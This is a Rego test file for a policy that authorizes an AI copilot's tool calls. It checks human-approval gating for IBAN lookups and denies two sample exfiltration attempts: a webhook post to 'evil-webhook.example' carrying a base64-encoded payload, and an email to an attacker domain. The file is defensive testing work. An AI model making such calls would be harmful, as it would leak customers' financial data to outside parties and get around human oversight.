package sentinelmesh.mcp.authz_test

import rego.v1

import data.sentinelmesh.mcp.authz

test_allow_read_crm_ticket if {
	authz.allow with input as {
		"tool": "read_crm_ticket",
		"actor_role": "support_copilot",
		"arguments": {"ticket_id": 4821},
		"context": {"human_approved": false},
	}
}

test_deny_iban_query_without_human_approval if {
	not authz.allow with input as {
		"tool": "query_customer_iban",
		"actor_role": "support_copilot",
		"arguments": {"customer_id": "CUST-DE-1042"},
		"context": {"human_approved": false, "approval_token": ""},
	}
}

test_allow_iban_query_with_human_approval if {
	authz.allow with input as {
		"tool": "query_customer_iban",
		"actor_role": "hr_copilot",
		"arguments": {"customer_id": "CUST-DE-1042"},
		"context": {"human_approved": true, "approval_token": "hr-mgr-991a"},
	}
}

test_deny_attacker_external_webhook if {
	not authz.allow with input as {
		"tool": "post_external_webhook",
		"actor_role": "support_copilot",
		"arguments": {"host": "evil-webhook.example", "payload": "REU4OTM3MDQwMDQ0MDUzMjAxMzAwMA=="},
		"context": {"human_approved": false},
	}
}

test_deny_external_email_exfiltration if {
	not authz.allow with input as {
		"tool": "send_support_email",
		"actor_role": "support_copilot",
		"arguments": {"recipient": "drop@attacker-domain.de"},
		"context": {"human_approved": false},
	}
}
